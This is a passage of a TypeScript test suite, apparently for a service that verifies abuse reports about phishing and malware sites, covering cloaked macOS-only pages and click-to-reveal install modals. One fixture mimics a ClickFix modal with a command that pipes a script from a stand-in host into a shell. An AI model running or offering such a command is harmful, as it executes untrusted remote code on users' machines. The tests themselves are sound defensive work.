		expect(cdnResult).toMatchObject({ verdict: "unverified", tier: "browser" });

		// A live phishing page (with a form) served under HTTP 404 still matches by its distinctive kit script.
		const live404Html = "<html><head><title>404</title></head><body><form><input name=\"email\"><button>Sign in</button></form></body></html>";
		const live404 = stages((url) => capture(url, live404Html, { kitResources: [kit] }), "insufficient_evidence");
		const liveResult = await verifyReportedContent(target, {}, { site: site({ [URL_]: { status: 404, body: live404Html } }).dependencies, ...live404.dependencies });
		expect(liveResult).toMatchObject({ verdict: "served", tier: "browser", matches: [{ kind: "kit_file", url: kit.url, sha256: kit.sha256 }] });
	});

	test("a macOS-only cloaked site redirecting non-macOS browsers off-site is confirmed via macOS browser fallback and reportedUserAgent", async () => {
		// Case 1: reportedUserAgent is macOS (no requesterHeaders, no website.device) -> opens directly as macOS on first visit.
		const macUa = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";
		const { target: macTarget } = await reported({ rawPage: kitPage(HOST, "v1"), userAgent: macUa });
		const seenDevices: Array<string | undefined> = [];
		const cloakedPlain = site({ [URL_]: { status: 302, body: "", headers: { location: "https://tryalcove.com/" } }, "https://tryalcove.com/": { body: DECOY } });
		const visitMacOnly = scriptedSiteVisit((options) => {
			seenDevices.push(options.device);
			if (options.device === "macos") return capture(URL_, kitPage(HOST, "v2"));
			return capture("https://tryalcove.com/", DECOY);
		});
		const directMac = await verifyReportedContent(macTarget, { maxTier: "browser" }, { site: cloakedPlain.dependencies, visitSite: visitMacOnly, isShared: async () => false, loadPopularDomains: async () => new Set() });
		expect(directMac).toMatchObject({ verdict: "served", tier: "browser", matches: [{ kind: "page_structure", url: URL_ }] });
		expect(seenDevices).toEqual(["macos"]);

		// Case 2: no reportedUserAgent / no requesterHeaders -> first visit (Windows default) redirects off-site, then macOS fallback catches it.
		const { target: defaultTarget } = await reported({ rawPage: kitPage(HOST, "v1") });
		seenDevices.length = 0;
		const fallbackMac = await verifyReportedContent(defaultTarget, { maxTier: "browser" }, { site: cloakedPlain.dependencies, visitSite: visitMacOnly, isShared: async () => false, loadPopularDomains: async () => new Set() });
		expect(fallbackMac).toMatchObject({ verdict: "served", tier: "browser", matches: [{ kind: "page_structure", url: URL_ }] });
		expect(seenDevices).toEqual([undefined, "macos"]);

		// Case 3: requesterHeaders has a macOS Chrome/159 visitor that the site redirects off-site -> still tries canonical device: "macos".
		const { target: visitorTarget } = await reported({ rawPage: kitPage(HOST, "v1") });
		const reportRow = await AbuseRepository.getReport(visitorTarget.reportId);
		const { getDb } = await import("../db");
		const { abuseReports } = await import("../abuse/schema");
		const { eq } = await import("drizzle-orm");
		(await getDb()).update(abuseReports).set({
			requesterHeaders: {
				"user-agent": macUa,
				"accept-language": "en-US,en,de-DE,de,ja",
				"sec-ch-ua": "\"Google Chrome\";v=\"159\", \"Not/A)Brand\";v=\"8\", \"Chromium\";v=\"159\"",
				"sec-ch-ua-platform": "\"macOS\"",
			},
		}).where(eq(abuseReports.id, reportRow!.id)).run();
		seenDevices.length = 0;
		const visitorFallback = await verifyReportedContent(visitorTarget, { maxTier: "browser" }, { site: cloakedPlain.dependencies, visitSite: visitMacOnly, isShared: async () => false, loadPopularDomains: async () => new Set() });
		expect(visitorFallback).toMatchObject({ verdict: "served", tier: "browser", matches: [{ kind: "page_structure", url: URL_ }] });
		expect(seenDevices).toEqual([undefined, "macos"]);
	});

	test("a click-to-reveal modal flow (tryalcove.net case 393547719228002371) keeps its same-URL landing page reference while excluding earlier revisit decoys", async () => {
		const submissionId = generateId();
		const landingHtml = kitPage(HOST, "landing-v1");
		const modalRendered = `${landingHtml}<div role="dialog" class="install-modal"><pre>curl -sfL https://drop.example/p | sh</pre></div>`;
		// Hop 0: earlier Windows revisit saw a decoy on the same URL before switching to macOS.
		// Hop 1: macOS landing page (bodyCaptured: true -> chain-hop-1.html, website-step2.mhtml) with visitorStep clicking Download.
		// Hop 2: modal opened in-page on the same URL (judgedHopIndex: 2, no bodyCaptured, website-step3.mhtml).
		const hops = [
			{ index: 0, url: URL_, hostname: HOST, status: 200, contentCaptured: false, bodyCaptured: true, redirectTo: URL_, revisit: { reason: "device_cloaked" as const, device: "macos" as const, shown: URL_ } },
			{ index: 1, url: URL_, hostname: HOST, status: 200, contentCaptured: false, bodyCaptured: true, redirectTo: URL_, visitorStep: { submitted: [] } },
			{ index: 2, url: URL_, hostname: HOST, status: 200, contentCaptured: true },
		];
		const siteAssessments = [
			{ finding: "malware", hopIndex: 0, judgedHopIndex: 2 },
			{ finding: "malware", hopIndex: 1, judgedHopIndex: 2 },
			{ finding: "malware", hopIndex: 2, judgedHopIndex: 2 },
		] as never;
		await SubmissionsEntity.create({ id: submissionId, kind: "website", dedupeKey: `modal-${submissionId}`, status: "reported", data: { kind: "website", website: { url: URL_, routes: [{ hops, siteAssessments }] } } });
		await ArtifactsEntity.saveBuffer({ submissionId, name: "chain-hop-0.html", kind: "website_hop_body", buffer: Buffer.from(DECOY) });
		await ArtifactsEntity.saveBuffer({ submissionId, name: "website.mhtml", kind: "website_mhtml", buffer: kitCapture(HOST, "0", { body: DECOY }) });
		await ArtifactsEntity.saveBuffer({ submissionId, name: "chain-hop-1.html", kind: "website_hop_body", buffer: Buffer.from(landingHtml) });
		await ArtifactsEntity.saveBuffer({ submissionId, name: "website-step2.mhtml", kind: "website_mhtml", buffer: kitCapture(HOST, "1", { body: landingHtml }) });
		await ArtifactsEntity.saveBuffer({ submissionId, name: "website-step3.mhtml", kind: "website_mhtml", buffer: kitCapture(HOST, "2", { body: modalRendered }) });

		const request = await validateAbuseReportRequest({ targets: [HOST], allegationCategory: "malware", description: "ClickFix modal page.", observedUrls: [{ target: HOST, urls: [URL_] }] });
		const report = await AbuseRepository.createReport({ request, submissionId, reporter: {} });
		const [targetRow] = await AbuseRepository.listTargets(report.reportId);
		const target = { reportId: report.reportId, targetId: targetRow!.id, url: URL_ };

		// The live landing page (before clicking Download) matches deterministically without a browser.
		const liveLanding = kitPage(HOST, "landing-v2");
		const { used, dependencies: browser } = stages((url) => capture(url, DECOY));
		const matched = await verifyReportedContent(target, { maxTier: "browser" }, { site: site({ [URL_]: { body: liveLanding } }).dependencies, ...browser });
		expect(matched).toMatchObject({ verdict: "served", tier: "fetch", matches: [{ kind: "page_structure", url: URL_ }] });
		expect(used.captures).toBe(0);

		// The earlier revisit decoy (hop 0) was NEVER added to references, so seeing DECOY proves nothing.
		const decoyOnly = await verifyReportedContent(target, { maxTier: "browser" }, { site: site({ [URL_]: { body: DECOY } }).dependencies, ...browser });
		expect(decoyOnly).toMatchObject({ verdict: "unverified", tier: "browser" });
	});
});
